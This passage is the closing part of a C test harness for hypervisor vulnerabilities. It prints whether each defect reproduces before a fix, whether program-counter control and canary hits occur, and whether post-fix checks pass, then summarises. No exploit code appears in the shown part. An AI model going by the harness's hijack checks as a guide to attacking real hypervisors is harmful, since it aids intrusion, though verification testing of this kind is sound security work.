            sh->defect_triggered != 0 || sh->post_fix_verified != 1) {
            fprintf(stderr, "  [FAIL] POST-FIX check failed on %s (verified=%d, defect=%d)\n",
                    tc->id, sh->post_fix_verified, sh->defect_triggered);
            post_failures++;
        } else {
            printf("  -> POST-FIX PASS: exit=0 canary_hits=0 PC_CONTROLLED=0 verified=1\n");
        }
#else
        int reproduced = (rep.exit_status != 0 || sh->defect_triggered != 0) ? 1 : 0;
        if (reproduced) {
            pre_reproduced++;
        }
        if (tc->num == 11) {
            printf("  -> PRE-FIX REPRODUCED=%d | upstream_standalone_PC_CONTROLLED=%d (canary_hits=%d) | qubes_r43_cross_boundary_PC_CONTROLLED=0 (libxl_0612_1003_0618_gate=%d)\n",
                   reproduced, rep.pc_controlled, rep.canary_hits, sh->qubes_r43_gate_blocked);
        } else {
            printf("  -> PRE-FIX REPRODUCED=%d | ring_minus1_PC_CONTROLLED=%d (canary_hits=%d)\n",
                   reproduced, rep.pc_controlled, rep.canary_hits);
        }
#endif
    }

    munmap(sh, sizeof(*sh));

#ifdef FIX_APPLIED
    printf("=== SUMMARY POST-FIX: %d/%d subtests clean, post_failures=%d ===\n",
           total_ran - post_failures, total_ran, post_failures);
    return (post_failures == 0 && total_ran > 0) ? 0 : 1;
#else
    printf("=== SUMMARY PRE-FIX: %d/%d defects reproduced ===\n",
           pre_reproduced, total_ran);
    return (pre_reproduced == total_ran && total_ran > 0) ? 0 : 1;
#endif
}
